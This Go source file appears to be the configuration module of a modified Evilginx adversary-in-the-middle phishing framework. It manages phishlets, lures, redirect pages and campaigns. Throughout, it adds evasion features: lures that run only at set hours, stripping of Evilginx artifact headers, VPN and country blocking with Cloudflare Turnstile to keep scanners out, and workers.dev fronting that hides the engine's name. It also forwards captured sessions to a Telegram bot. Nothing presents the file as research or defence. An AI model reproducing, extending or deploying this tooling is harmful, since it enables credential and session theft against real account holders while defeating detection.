	return c.PhishletConfig(site).Enabled
}

func (c *Config) IsSiteHidden(site string) bool {
	return !c.PhishletConfig(site).Visible
}

func (c *Config) GetEnabledSites() []string {
	var sites []string
	for k, o := range c.phishletConfig {
		if o.Enabled {
			sites = append(sites, k)
		}
	}
	return sites
}

func (c *Config) SetBlacklistMode(mode string) {
	if stringExists(mode, BLACKLIST_MODES) {
		c.blacklistConfig.Mode = mode
		c.cfg.Set(CFG_BLACKLIST, c.blacklistConfig)
		c.cfg.WriteConfig()
	}
	log.Info("blacklist mode set to: %s", mode)
}

func (c *Config) SetUnauthUrl(_url string) {
	c.general.UnauthUrl = _url
	c.cfg.Set(CFG_GENERAL, c.general)
	log.Info("unauthorized request redirection URL set to: %s", _url)
	c.cfg.WriteConfig()
}

func (c *Config) EnableAutocert(enabled bool) {
	c.general.Autocert = enabled
	if enabled {
		log.Info("autocert is now enabled")
	} else {
		log.Info("autocert is now disabled")
	}
	c.cfg.Set(CFG_GENERAL, c.general)
	c.cfg.WriteConfig()
}

func (c *Config) refreshActiveHostnames() {
	c.activeHostnames = []string{}
	sites := c.GetEnabledSites()
	for _, site := range sites {
		pl, err := c.GetPhishlet(site)
		if err != nil {
			continue
		}
		for _, host := range pl.GetPhishHosts(false) {
			c.activeHostnames = append(c.activeHostnames, strings.ToLower(host))
		}
	}
	for _, l := range c.lures {
		if stringExists(l.Phishlet, sites) {
			if l.Hostname != "" {
				c.activeHostnames = append(c.activeHostnames, strings.ToLower(l.Hostname))
			}
		}
	}
}

func (c *Config) GetActiveHostnames(site string) []string {
	var ret []string
	sites := c.GetEnabledSites()
	for _, _site := range sites {
		if site == "" || _site == site {
			pl, err := c.GetPhishlet(_site)
			if err != nil {
				continue
			}
			for _, host := range pl.GetPhishHosts(false) {
				ret = append(ret, strings.ToLower(host))
			}
		}
	}
	for _, l := range c.lures {
		if site == "" || l.Phishlet == site {
			if l.Hostname != "" {
				hostname := strings.ToLower(l.Hostname)
				ret = append(ret, hostname)
			}
		}
	}
	return ret
}

func (c *Config) IsActiveHostname(host string) bool {
	host = strings.ToLower(host)
	if host[len(host)-1:] == "." {
		host = host[:len(host)-1]
	}
	for _, h := range c.activeHostnames {
		if h == host {
			return true
		}
	}
	return false
}

func (c *Config) AddPhishlet(site string, pl *Phishlet) {
	c.phishletNames = append(c.phishletNames, site)
	c.phishlets[site] = pl
	c.VerifyPhishlets()
}

func (c *Config) AddSubPhishlet(site string, parent_site string, customParams map[string]string) error {
	pl, err := c.GetPhishlet(parent_site)
	if err != nil {
		return err
	}
	_, err = c.GetPhishlet(site)
	if err == nil {
		return fmt.Errorf("phishlet '%s' already exists", site)
	}
	sub_pl, err := NewPhishlet(site, pl.Path, &customParams, c)
	if err != nil {
		return err
	}
	sub_pl.ParentName = parent_site

	c.phishletNames = append(c.phishletNames, site)
	c.phishlets[site] = sub_pl
	c.VerifyPhishlets()

	return nil
}

func (c *Config) DeleteSubPhishlet(site string) error {
	pl, err := c.GetPhishlet(site)
	if err != nil {
		return err
	}
	if pl.ParentName == "" {
		return fmt.Errorf("phishlet '%s' can't be deleted - you can only delete child phishlets.", site)
	}

	c.phishletNames = removeString(site, c.phishletNames)
	delete(c.phishlets, site)
	delete(c.phishletConfig, site)
	c.SavePhishlets()
	return nil
}

func (c *Config) LoadSubPhishlets() {
	var subphishlets []*SubPhishlet
	c.cfg.UnmarshalKey(CFG_SUBPHISHLETS, &subphishlets)
	for _, spl := range subphishlets {
		err := c.AddSubPhishlet(spl.Name, spl.ParentName, spl.Params)
		if err != nil {
			log.Error("phishlets: %s", err)
		}
	}
}

func (c *Config) SaveSubPhishlets() {
	var subphishlets []*SubPhishlet
	for _, pl := range c.phishlets {
		if pl.ParentName != "" {
			spl := &SubPhishlet{
				Name:       pl.Name,
				ParentName: pl.ParentName,
				Params:     pl.customParams,
			}
			subphishlets = append(subphishlets, spl)
		}
	}

	c.cfg.Set(CFG_SUBPHISHLETS, subphishlets)
	c.cfg.WriteConfig()
}

func (c *Config) VerifyPhishlets() {
	hosts := make(map[string]string)

	for site, pl := range c.phishlets {
		if pl.isTemplate {
			continue
		}
		for _, ph := range pl.proxyHosts {
			phish_host := combineHost(ph.phish_subdomain, ph.domain)
			orig_host := combineHost(ph.orig_subdomain, ph.domain)
			if c_site, ok := hosts[phish_host]; ok {
				log.Warning("phishlets: hostname '%s' collision between '%s' and '%s' phishlets", phish_host, site, c_site)
			} else if c_site, ok := hosts[orig_host]; ok {
				log.Warning("phishlets: hostname '%s' collision between '%s' and '%s' phishlets", orig_host, site, c_site)
			}
			hosts[phish_host] = site
			hosts[orig_host] = site
		}
	}
}

func (c *Config) CleanUp() {

	for k := range c.phishletConfig {
		_, err := c.GetPhishlet(k)
		if err != nil {
			delete(c.phishletConfig, k)
		}
	}
	c.SavePhishlets()
}

func (c *Config) AddLure(site string, l *Lure) {
	c.lures = append(c.lures, l)
	c.lureIds = append(c.lureIds, GenRandomToken())
	c.cfg.Set(CFG_LURES, c.lures)
	c.cfg.WriteConfig()
	c.refreshActiveHostnames()
}

func (c *Config) SetLure(index int, l *Lure) error {
	if index >= 0 && index < len(c.lures) {
		c.lures[index] = l
	} else {
		return fmt.Errorf("index out of bounds: %d", index)
	}
	c.cfg.Set(CFG_LURES, c.lures)
	c.cfg.WriteConfig()
	c.refreshActiveHostnames()
	return nil
}

func (c *Config) DeleteLures(index []int) []int {
	tlures := []*Lure{}
	tlureIds := []string{}
	di := []int{}
	for n, l := range c.lures {
		if !intExists(n, index) {
			tlures = append(tlures, l)
			tlureIds = append(tlureIds, c.lureIds[n])
		} else {
			di = append(di, n)
		}
	}
	if len(di) > 0 {
		c.lures = tlures
		c.lureIds = tlureIds
		c.cfg.Set(CFG_LURES, c.lures)
		c.cfg.WriteConfig()
	}
	return di
}

// GetLures returns the configured lures.
func (c *Config) GetLures() []*Lure {
	return c.lures
}

func (c *Config) GetLure(index int) (*Lure, error) {
	if index >= 0 && index < len(c.lures) {
		return c.lures[index], nil
	} else {
		return nil, fmt.Errorf("index out of bounds: %d", index)
	}
}

// GetAutoLureByHostname returns the first auto-rotating lure whose Hostname matches,
// along with its index in the lures slice. Returns nil, -1 if none found.
func (c *Config) GetAutoLureByHostname(hostname string) (*Lure, int) {
	for i, l := range c.lures {
		if l.AutoRotate && strings.EqualFold(l.Hostname, hostname) {
			return l, i
		}
	}
	return nil, -1
}

// isLureActiveNow returns false when the lure has time-gating configured and
// the current time falls outside the allowed window, true otherwise.
func isLureActiveNow(l *Lure) bool {
	if l.ActiveHours == "" && l.ActiveDays == "" {
		return true
	}

	loc := time.UTC
	if l.ActiveTZ != "" {
		if tz, err := time.LoadLocation(l.ActiveTZ); err == nil {
			loc = tz
		}
	}
	now := time.Now().In(loc)

	if l.ActiveDays != "" {
		dayMap := map[string]time.Weekday{
			"Mon": time.Monday, "Tue": time.Tuesday, "Wed": time.Wednesday,
			"Thu": time.Thursday, "Fri": time.Friday, "Sat": time.Saturday,
			"Sun": time.Sunday,
		}
		dayOk := false
		for _, d := range strings.Split(l.ActiveDays, ",") {
			if wd, ok := dayMap[strings.TrimSpace(d)]; ok && now.Weekday() == wd {
				dayOk = true
				break
			}
		}
		if !dayOk {
			return false
		}
	}

	if l.ActiveHours != "" {
		parts := strings.SplitN(l.ActiveHours, "-", 2)
		if len(parts) == 2 {
			sp := strings.SplitN(parts[0], ":", 2)
			ep := strings.SplitN(parts[1], ":", 2)
			if len(sp) == 2 && len(ep) == 2 {
				sh, _ := strconv.Atoi(sp[0])
				sm, _ := strconv.Atoi(sp[1])
				eh, _ := strconv.Atoi(ep[0])
				em, _ := strconv.Atoi(ep[1])
				nowM := now.Hour()*60 + now.Minute()
				startM := sh*60 + sm
				endM := eh*60 + em
				if nowM < startM || nowM >= endM {
					return false
				}
			}
		}
	}
	return true
}

func (c *Config) GetLureByPath(site string, host string, path string) (*Lure, error) {
	for _, l := range c.lures {
		if l.Phishlet == site {
			pl, err := c.GetPhishlet(site)
			if err == nil {
				if host == l.Hostname || host == pl.GetLandingPhishHost() {
					if l.Path == path {
						if !isLureActiveNow(l) {
							return nil, fmt.Errorf("lure for path '%s' is outside active hours", path)
						}
						return l, nil
					}
				}
			}
		}
	}
	return nil, fmt.Errorf("lure for path '%s' not found", path)
}

// FindLureByPath searches all lures across all phishlets, matching by host and
// path without restricting to a specific phishlet name. Returns the matching
// lure and its owning phishlet so the caller can override hostname-based
// phishlet resolution with the authoritative lure owner.
func (c *Config) FindLureByPath(host string, path string) (*Lure, *Phishlet, error) {
	for _, l := range c.lures {
		pl, err := c.GetPhishlet(l.Phishlet)
		if err != nil {
			continue
		}
		if l.Hostname != "" {
			if host != l.Hostname {
				continue
			}
		} else {
			if host != pl.GetLandingPhishHost() {
				continue
			}
		}
		if l.Path == path {
			if !isLureActiveNow(l) {
				return nil, nil, fmt.Errorf("lure for path '%s' is outside active hours", path)
			}
			return l, pl, nil
		}
	}
	return nil, nil, fmt.Errorf("no lure for path '%s' on host '%s'", path, host)
}

func (c *Config) GetPhishlet(site string) (*Phishlet, error) {
	k, ok := c.phishletSiteKey(site)
	if !ok {
		return nil, fmt.Errorf("phishlet '%s' not found", site)
	}
	return c.phishlets[k], nil
}

// ReloadPhishlet replaces an existing phishlet in memory (for hot-reload without restart).
// Returns an error if the phishlet name is not already registered.
func (c *Config) ReloadPhishlet(site string, pl *Phishlet) error {
	k, ok := c.phishletSiteKey(site)
	if !ok {
		return fmt.Errorf("phishlet '%s' not found", site)
	}
	c.phishlets[k] = pl
	c.VerifyPhishlets()
	return nil
}

func (c *Config) GetPhishletNames() []string {
	return c.phishletNames
}

func (c *Config) GetSiteDomain(site string) (string, bool) {
	if k, ok := c.phishletConfigKey(site); ok {
		return c.phishletConfig[k].Hostname, true
	}
	return "", false
}

func (c *Config) GetSiteUnauthUrl(site string) (string, bool) {
	if k, ok := c.phishletConfigKey(site); ok {
		return c.phishletConfig[k].UnauthUrl, true
	}
	return "", false
}

func (c *Config) GetBaseDomain() string {
	return c.general.Domain
}

func (c *Config) GetServerExternalIP() string {
	return c.general.ExternalIpv4
}

func (c *Config) GetServerBindIP() string {
	return c.general.BindIpv4
}

func (c *Config) GetHttpsPort() int {
	return c.general.HttpsPort
}

func (c *Config) GetDnsPort() int {
	return c.general.DnsPort
}

func (c *Config) GetRedirectorsDir() string {
	return c.redirectorsDir
}

func (c *Config) GetBlacklistMode() string {
	return c.blacklistConfig.Mode
}

func (c *Config) IsAutocertEnabled() bool {
	return c.general.Autocert
}

func (c *Config) GetGoPhishAdminUrl() string {
	return c.gophishConfig.AdminUrl
}

func (c *Config) GetGoPhishApiKey() string {
	return c.gophishConfig.ApiKey
}

func (c *Config) GetGoPhishInsecureTLS() bool {
	return c.gophishConfig.InsecureTLS
}

func (c *Config) ValidateTelegramConfig() error {
	if c.general.Chatid == "" {
		return fmt.Errorf("Telegram chat ID is not set")
	}
	if c.general.Teletoken == "" {
		return fmt.Errorf("Telegram bot token is not set")
	}
	return nil
}

func (c *Config) SetChatid(chatid string) {
	c.general.Chatid = chatid
	c.cfg.Set(CFG_GENERAL, c.general)
	log.Info("Telegram Chat ID set to: %s", chatid)
	c.cfg.WriteConfig()
}

func (c *Config) SetTeletoken(token string) {
	c.general.Teletoken = token
	c.cfg.Set(CFG_GENERAL, c.general)
	log.Info("Telegram Bot Token set to: %s", token)
	c.cfg.WriteConfig()
}

func (c *Config) SetStripHeaders(enabled bool) {
	c.general.StripHeaders = enabled
	c.cfg.Set(CFG_GENERAL, c.general)
	if enabled {
		log.Info("header stripping enabled - all Evilginx artifact headers will be removed")
	} else {
		log.Info("header stripping disabled")
	}
	c.cfg.WriteConfig()
}

func (c *Config) IsStripHeadersEnabled() bool {
	return c.general.StripHeaders
}

// Login prompt modes. off never touches the authorization request, so a visitor
// already signed in to the provider lands straight on the app: a session-only,
// anonymous capture unless they happen to be prompted anyway.
const (
	LOGIN_PROMPT_OFF            = "off"
	LOGIN_PROMPT_LOGIN          = "login"
	LOGIN_PROMPT_SELECT_ACCOUNT = "select_account"
)

// LOGIN_PROMPTS is the canonical set of modes, used for validation and for the
// error message, so there is one source of truth for what is accepted.
var LOGIN_PROMPTS = []string{LOGIN_PROMPT_OFF, LOGIN_PROMPT_LOGIN, LOGIN_PROMPT_SELECT_ACCOUNT}

// NormalizeLoginPrompt maps the accepted spellings, including the legacy
// force_login booleans, onto a mode. It returns "" for an unrecognised or empty
// value, which callers read as "inherit the global setting".
func NormalizeLoginPrompt(v string) string {
	switch strings.ToLower(strings.TrimSpace(v)) {
	case LOGIN_PROMPT_OFF, "false", "no", "0":
		return LOGIN_PROMPT_OFF
	case LOGIN_PROMPT_LOGIN, "on", "true", "yes", "1":
		return LOGIN_PROMPT_LOGIN
	case LOGIN_PROMPT_SELECT_ACCOUNT, "select-account", "selectaccount":
		return LOGIN_PROMPT_SELECT_ACCOUNT
	}
	return ""
}

// NormalizeOnOff maps the accepted on/off spellings. It returns "" for an
// unrecognised or empty value, which callers read as "unset / inherit".
func NormalizeOnOff(v string) string {
	switch strings.ToLower(strings.TrimSpace(v)) {
	case "on", "true", "yes", "1", "enabled":
		return "on"
	case "off", "false", "no", "0", "disabled":
		return "off"
	}
	return ""
}

func (c *Config) GetLoginPrompt() string {
	if v := NormalizeLoginPrompt(c.general.LoginPrompt); v != "" {
		return v
	}
	// login_prompt unset: honour the legacy boolean rather than the zero value.
	if c.general.ForceLogin {
		return LOGIN_PROMPT_LOGIN
	}
	return LOGIN_PROMPT_OFF
}

// LoginPromptFor resolves the prompt mode for one visit. A per-lure override wins
// over the global setting; an empty lure value means inherit.
func (c *Config) LoginPromptFor(l *Lure) string {
	if l != nil {
		if v := NormalizeLoginPrompt(l.LoginPrompt); v != "" {
			return v
		}
	}
	return c.GetLoginPrompt()
}

// SetLoginPrompt stores the global mode and mirrors it into the legacy
// force_login boolean so pre-existing configs and tooling stay truthful.
func (c *Config) SetLoginPrompt(prompt string) error {
	v := NormalizeLoginPrompt(prompt)
	if !stringExists(v, LOGIN_PROMPTS) {
		return fmt.Errorf("login_prompt: expected %s (got %q)", strings.Join(LOGIN_PROMPTS, ", "), prompt)
	}
	c.general.LoginPrompt = v
	c.general.ForceLogin = v != LOGIN_PROMPT_OFF
	c.cfg.Set("general.login_prompt", v)
	c.cfg.Set("general.force_login", c.general.ForceLogin)
	log.Info("login prompt set to '%s'", v)
	c.cfg.WriteConfig()
	return nil
}

// SetForceLogin is the legacy alias for SetLoginPrompt(login|off).
func (c *Config) SetForceLogin(enabled bool) {
	prompt := LOGIN_PROMPT_OFF
	if enabled {
		prompt = LOGIN_PROMPT_LOGIN
	}
	_ = c.SetLoginPrompt(prompt)
}

// IsForceLoginEnabled reports whether any prompt is applied, i.e. the mode is not
// off. Kept for the existing callers and for the legacy API field.
func (c *Config) IsForceLoginEnabled() bool {
	return c.GetLoginPrompt() != LOGIN_PROMPT_OFF
}

// --- Cloudflare front -------------------------------------------------------

// GetFront returns the global front setting (on|off, default off).
func (c *Config) GetFront() string {
	if v := NormalizeOnOff(c.general.Front); v != "" {
		return v
	}
	return "off"
}

func (c *Config) IsFrontEnabled() bool {
	return c.GetFront() == "on"
}

// SetFront stores the global front default. off leaves the plain subdomain links
// untouched; on makes new and inheriting pages offer their workers.dev link.
func (c *Config) SetFront(v string) error {
	n := NormalizeOnOff(v)
	if n == "" {
		return fmt.Errorf("front: expected on or off (got %q)", v)
	}
	c.general.Front = n
	c.cfg.Set("general.front", n)
	log.Info("cloudflare front %s", n)
	c.cfg.WriteConfig()
	return nil
}

// FrontEnabled reports whether a page should expose its workers.dev link. A
// per-page override wins; an empty page value inherits the global setting.
func (c *Config) FrontEnabled(rp *RedirectPage) bool {
	if rp != nil {
		if v := NormalizeOnOff(rp.Front); v != "" {
			return v == "on"
		}
	}
	return c.IsFrontEnabled()
}

// SanitizeDNSLabel reduces s to a valid single DNS label: lowercase, only
// [a-z0-9-], no leading/trailing hyphen, at most 54 chars (leaving room for the
// account's workers.dev suffix).
func SanitizeDNSLabel(s string) string {
	var b strings.Builder
	for _, c := range strings.ToLower(strings.TrimSpace(s)) {
		switch {
		case c >= 'a' && c <= 'z', c >= '0' && c <= '9':
			b.WriteRune(c)
		case c == '-' || c == '.' || c == '_' || c == ' ':
			b.WriteRune('-')
		}
	}
	out := strings.Trim(b.String(), "-")
	if len(out) > 54 {
		out = out[:54]
	}
	return strings.Trim(out, "-")
}

// FrontWorkerLabel is the workers.dev label a page publishes itself under.
//
// Per page on purpose: one worker per link, so the label can be anything the
// operator likes and the link reads like a hostname instead of exposing the
// engine's own name. Empty front_worker falls back to the page's subdomain, which
// usually mirrors the campaign (page "doc" -> "doc.<account>.workers.dev").
func FrontWorkerLabel(rp *RedirectPage) string {
	if rp == nil {
		return "page"
	}
	label := rp.FrontWorker
	if strings.TrimSpace(label) == "" {
		label = rp.Subdomain
	}
	if label = SanitizeDNSLabel(label); label == "" {
		return "page"
	}
	return label
}

func (c *Config) GetStripHeadersStatus() string {
	if c.general.StripHeaders {
		return "on"
	}
	return "off"
}

func (c *Config) GetTelegramChatID() string {
	return c.general.Chatid
}

func (c *Config) GetTelegramBotToken() string {
	return c.general.Teletoken
}

func (c *Config) GetTelegramEnabled() bool {
	return c.general.TelegramEnabled
}

func (c *Config) GetLureCount() int {
	return len(c.lures)
}

func (c *Config) GetHttpPort() int {
	if c.general.HttpPort == 0 {
		return 80
	}
	return c.general.HttpPort
}

func (c *Config) GetUnauthUrl() string {
	return c.general.UnauthUrl
}

// IsUnauthRedirectEnabled returns true when unauthorized/blocked requests should be
// answered with a 302 redirect to unauth_url rather than a rendered fake page.
func (c *Config) IsUnauthRedirectEnabled() bool {
	return c.general.UnauthRedirect
}

func (c *Config) SetUnauthRedirect(enabled bool) {
	c.general.UnauthRedirect = enabled
	c.cfg.Set(CFG_GENERAL, c.general)
	if enabled {
		log.Info("unauthorized requests will be redirected (302) to unauth_url")
	} else {
		log.Info("unauthorized requests will be served a rendered copy of unauth_url")
	}
	c.cfg.WriteConfig()
}

func (c *Config) SetHttpPort(port int) {
	c.general.HttpPort = port
	c.cfg.Set(CFG_GENERAL, c.general)
	c.cfg.WriteConfig()
}

// PhishletSiteFromFile maps a file in the phishlets directory to its site name.
//
// Only an exact "<site>.yaml" counts. A loose regex also accepts backups such as
// "o365new.yaml.bak-opt", which resolve to the same site name as the real file:
// both load, the alphabetically later directory entry wins, and editing the
// visible file then appears to have no effect.
func PhishletSiteFromFile(filename string) (string, bool) {
	if !strings.HasSuffix(filename, ".yaml") {
		return "", false
	}
	name := strings.TrimSuffix(filename, ".yaml")
	if name == "" {
		return "", false
	}
	return name, true
}

// PhishletFile is one loadable file found in the phishlets directory.
type PhishletFile struct {
	Site string
	Path string
}

// ScanPhishletsDir lists the phishlets in dir and reports, loudly, every file it
// refuses to load.
//
// Only an exact "<site>.yaml" is a phishlet. A backup such as
// "o365new.yaml.bak-opt" used to match the loose regex
// "([a-zA-Z0-9-.]*)\.yaml", so it resolved to the same site name as the real
// file: both loaded, the alphabetically later directory entry silently won, and
// editing the visible file then appeared to do nothing. The same pass reports two
// files claiming one site, which is the remaining shadowing case.
func ScanPhishletsDir(dir string) ([]PhishletFile, []string, error) {
	files, err := os.ReadDir(dir)
	if err != nil {
		return nil, nil, err
	}
	var out []PhishletFile
	var warnings []string
	seen := map[string]string{}
	for _, f := range files {
		if f.IsDir() {
			continue
		}
		name := f.Name()
		site, ok := PhishletSiteFromFile(name)
		if !ok {
			// only bother about files that look like a phishlet
			if strings.Contains(strings.ToLower(name), ".yaml") {
				warnings = append(warnings, fmt.Sprintf("ignoring '%s': not a '<site>.yaml' file, so it is not loaded (backup or stray file)", name))
			}
			continue
		}
		if prev, dup := seen[site]; dup {
			warnings = append(warnings, fmt.Sprintf("'%s' and '%s' both map to phishlet '%s': '%s' wins and '%s' is shadowed", prev, name, site, name, prev))
		}
		seen[site] = name
		out = append(out, PhishletFile{Site: site, Path: filepath.Join(dir, name)})
	}
	sort.Slice(warnings, func(i, j int) bool { return warnings[i] < warnings[j] })
	return out, warnings, nil
}

// DuplicatePhishSubs reports phish_subdomain values declared by more than one
// proxy host of this phishlet.
//
// A duplicate phish_sub means two origin hosts share one phished hostname, and
// the reverse mapping is then decided by declaration order: the inbound request
// path (replaceHostWithOriginal) returns the first match while the body rewriter
// (patchUrls) keeps the last. Which origin a phished hostname resolves to is
// therefore silent and inconsistent. Loading still succeeds, because stock
// phishlets rely on it.
func (p *Phishlet) DuplicatePhishSubs() []string {
	bySub := map[string][]string{}
	for _, ph := range p.proxyHosts {
		orig := combineHost(ph.orig_subdomain, ph.domain)
		bySub[ph.phish_subdomain] = append(bySub[ph.phish_subdomain], orig)
	}
	var subs []string
	for sub, origs := range bySub {
		if len(origs) > 1 {
			subs = append(subs, sub)
		}
	}
	sort.Strings(subs)
	var out []string
	for _, sub := range subs {
		origs := bySub[sub]
		sort.Strings(origs)
		label := sub
		if label == "" {
			label = "(empty)"
		}
		out = append(out, fmt.Sprintf("phish_sub '%s' is declared by %d hosts (%s): the first wins inbound, the last wins in body rewrites",
			label, len(origs), strings.Join(origs, ", ")))
	}
	return out
}

func (c *Config) GetPhishletsDir() string {
	if c.phishletsDir != "" {
		return c.phishletsDir
	}
	return "phishlets"
}

// =============================================================================
// GEOIP CONFIGURATION METHODS — ADD AT THE VERY END OF THE FILE
// =============================================================================

// SetGeoIP stores the GeoIP database instance for use by HttpProxy and other components.
func (c *Config) SetGeoIP(g *GeoIPDatabase) {
	globalConfigMu.Lock()
	defer globalConfigMu.Unlock()
	globalGeoIP = g
}

// GetGeoIP returns the GeoIP database instance, or nil if not configured.
func (c *Config) GetGeoIP() *GeoIPDatabase {
	globalConfigMu.RLock()
	defer globalConfigMu.RUnlock()
	return globalGeoIP
}

// SetBlockVPN enables or disables automatic blocking of VPN/proxy/datacenter visitors.
func (c *Config) SetBlockVPN(block bool) {
	globalConfigMu.Lock()
	defer globalConfigMu.Unlock()
	globalBlockVPN = block
}

// GetBlockVPN returns whether VPN/proxy/datacenter blocking is enabled.
func (c *Config) GetBlockVPN() bool {
	globalConfigMu.RLock()
	defer globalConfigMu.RUnlock()
	return globalBlockVPN
}

// SetBlockedCountries stores the list of country ISO codes to block.
func (c *Config) SetBlockedCountries(countries []string) {
	globalConfigMu.Lock()
	defer globalConfigMu.Unlock()
	globalBlockedCountries = countries
}

// GetBlockedCountries returns the list of blocked country ISO codes.
func (c *Config) GetBlockedCountries() []string {
	globalConfigMu.RLock()
	defer globalConfigMu.RUnlock()
	return globalBlockedCountries
}

// --- Dashboard subdomain ---

func (c *Config) SetDashboardSubdomain(sub string) {
	c.general.DashboardSubdomain = sub
	c.cfg.Set("general.dashboard_sub", sub)
	c.cfg.WriteConfig()
}

func (c *Config) GetDashboardSubdomain() string {
	return c.general.DashboardSubdomain
}

// GetDashboardHost returns the full hostname for the dashboard virtual host,
// or "" if no subdomain is configured or no base domain is set.
func (c *Config) GetDashboardHost() string {
	sub := c.general.DashboardSubdomain
	domain := c.general.Domain
	if sub == "" || domain == "" {
		return ""
	}
	return sub + "." + domain
}

func (c *Config) SetDashboardUser(user string) {
	c.general.DashboardUser = user
	c.cfg.Set("general.dashboard_user", user)
	c.cfg.WriteConfig()
}

func (c *Config) GetDashboardUser() string {
	return c.general.DashboardUser
}

func (c *Config) SetDashboardPass(pass string) {
	c.general.DashboardPass = pass
	c.cfg.Set("general.dashboard_pass", pass)
	c.cfg.WriteConfig()
}

func (c *Config) GetDashboardPass() string {
	return c.general.DashboardPass
}

// GetDashboardUsers returns a copy of the phishlet-scoped dashboard viewers.
func (c *Config) GetDashboardUsers() []DashboardUser {
	if c == nil || c.general == nil {
		return nil
	}
	out := make([]DashboardUser, 0, len(c.general.DashboardUsers))
	for _, u := range c.general.DashboardUsers {
		cp := u
		cp.Phishlets = append([]string(nil), u.Phishlets...)
		out = append(out, cp)
	}
	return out
}

// SetDashboardUsers stores the phishlet-scoped dashboard viewers in config.json.
func (c *Config) SetDashboardUsers(users []DashboardUser) {
	if c == nil || c.general == nil {
		return
	}
	clean := make([]DashboardUser, 0, len(users))
	for _, u := range users {
		cp := u
		cp.Phishlets = append([]string(nil), u.Phishlets...)
		clean = append(clean, cp)
	}
	c.general.DashboardUsers = clean
	if c.cfg != nil {
		c.cfg.Set("general.dashboard_users", clean)
		_ = c.cfg.WriteConfig()
	}
}

// --- Cloudflare Turnstile ---

func (c *Config) SetTurnstileKeys(siteKey, secretKey string) {
	c.general.TurnstileSiteKey = siteKey
	c.general.TurnstileSecretKey = secretKey
	c.cfg.Set(CFG_GENERAL, c.general)
	c.cfg.WriteConfig()
}

func (c *Config) GetTurnstileSiteKey() string {
	return c.general.TurnstileSiteKey
}

func (c *Config) GetTurnstileSecretKey() string {
	return c.general.TurnstileSecretKey
}

// --- Redirect pages ---

func (c *Config) SetRedirectsDir(dir string) {
	c.redirectsDir = dir
}

func (c *Config) GetRedirectsDir() string {
	return c.redirectsDir
}

func (c *Config) GetRedirectPages() []*RedirectPage {
	return c.redirectPages
}

func (c *Config) GetRedirectPageByHost(host string) *RedirectPage {
	domain := c.general.Domain
	if domain == "" {
		return nil
	}
	for _, rp := range c.redirectPages {
		h := rp.Subdomain + "." + domain
		if rp.Subdomain == "" {
			h = domain // an empty subdomain is the apex
		}
		if h == host {
			return rp
		}
	}
	return nil
}

func (c *Config) AddRedirectPage(rp *RedirectPage) {
	c.redirectPages = append(c.redirectPages, rp)
	c.cfg.Set(CFG_REDIRECTS, c.redirectPages)
	c.cfg.WriteConfig()
}

// SaveRedirectPages persists the redirect pages. Edits mutate the page in place,
// so the caller must ask for the write; without it a restart dropped the change.
func (c *Config) SaveRedirectPages() error {
	c.cfg.Set(CFG_REDIRECTS, c.redirectPages)
	return c.cfg.WriteConfig()
}

func (c *Config) DeleteRedirectPage(idx int) error {
	if idx < 0 || idx >= len(c.redirectPages) {
		return fmt.Errorf("index out of bounds: %d", idx)
	}
	c.redirectPages = append(c.redirectPages[:idx], c.redirectPages[idx+1:]...)
	c.cfg.Set(CFG_REDIRECTS, c.redirectPages)
	c.cfg.WriteConfig()
	return nil
}

// --- Campaigns ---

// GetCampaignSecret returns the AES-GCM key material used for campaign lead
// tokens, generating and persisting a random secret on first use.
func (c *Config) GetCampaignSecret() string {
	if c == nil {
		return ""
	}
	c.campaignMu.Lock()
	defer c.campaignMu.Unlock()
	if c.general == nil {
		c.general = &GeneralConfig{}
	}
	if c.general.CampaignSecret == "" {
		b := make([]byte, 32)
		if _, err := crand.Read(b); err == nil {
			c.general.CampaignSecret = base64.RawURLEncoding.EncodeToString(b)
		}
		if c.cfg != nil {
			c.cfg.Set(CFG_GENERAL, c.general)
			_ = c.cfg.WriteConfig()
		}
	}
	return c.general.CampaignSecret
}

func (c *Config) GetCampaigns() []*Campaign {
	if c == nil {
		return nil
	}
	c.campaignMu.Lock()
	defer c.campaignMu.Unlock()
	return append([]*Campaign(nil), c.campaigns...)
}

// GetCampaignBySlug resolves the campaign's primary slug or any additional link
// alias. It returns the owning campaign and the matched additional link (nil
// for the primary link).
func (c *Config) GetCampaignBySlug(slug string) (*Campaign, *CampaignLink) {
	if c == nil {
		return nil, nil
	}
	slug = strings.ToLower(strings.TrimSpace(slug))
	if slug == "" {
		return nil, nil
	}
	c.campaignMu.Lock()
	defer c.campaignMu.Unlock()
	for _, cp := range c.campaigns {
		if cp == nil {
			continue
		}
		if strings.ToLower(cp.Slug) == slug {
			return cp, nil
		}
	}
	for _, cp := range c.campaigns {
		if cp == nil {
			continue
		}
		for i := range cp.Links {
			if strings.ToLower(strings.TrimSpace(cp.Links[i].Slug)) == slug {
				return cp, &cp.Links[i]
			}
		}
	}
	return nil, nil
}

func (c *Config) GetCampaign(slug string) *Campaign {
	if c == nil {
		return nil
	}
	slug = strings.ToLower(strings.TrimSpace(slug))
	c.campaignMu.Lock()
	defer c.campaignMu.Unlock()
	for _, cp := range c.campaigns {
		if strings.ToLower(cp.Slug) == slug {
			return cp
		}
	}
	return nil
}

// IsCampaignHost reports whether host is the default go.<base> entry host or
// the configured fallback host of any enabled campaign or link.
func (c *Config) IsCampaignHost(host string) bool {
	if c == nil {
		return false
	}
	host = strings.ToLower(strings.TrimSpace(host))
	if host == "" {
		return false
	}
	base := strings.ToLower(strings.TrimSpace(c.GetBaseDomain()))
	if base != "" && host == "go."+base {
		return true
	}
	c.campaignMu.Lock()
	defer c.campaignMu.Unlock()
	for _, cp := range c.campaigns {
		if cp == nil || !cp.Enabled {
			continue
		}
		h := strings.ToLower(strings.TrimSpace(cp.Host))
		if h != "" && h == host {
			return true
		}
		for i := range cp.Links {
			l := &cp.Links[i]
			if !l.Enabled {
				continue
			}
			lh := strings.ToLower(strings.TrimSpace(l.Host))
			if lh != "" && lh == host {
				return true
			}
		}
	}
	return false
}

// CampaignFrontEnabled reports whether a campaign link should publish a
// workers.dev front. Link override wins over campaign override, which wins over
// the global front default.
func (c *Config) CampaignFrontEnabled(cp *Campaign, link *CampaignLink) bool {
	if link != nil {
		if v := NormalizeOnOff(link.Front); v != "" {
			return v == "on"
		}
	}
	if cp != nil {
		if v := NormalizeOnOff(cp.Front); v != "" {
			return v == "on"
		}
	}
	return c.IsFrontEnabled()
}

func (c *Config) CampaignFrontWorkerLabel(label, fallback string) string {
	label = SanitizeDNSLabel(label)
	if label == "" {
		label = SanitizeDNSLabel(fallback)
	}
	if label == "" {
		return "campaign"
	}
	return label
}

// CampaignLinkHost returns the effective public host for a campaign link.
func CampaignLinkHost(cp *Campaign, link *CampaignLink, base string) string {
	if link != nil {
		if h := strings.ToLower(strings.TrimSpace(link.Host)); h != "" {
			return h
		}
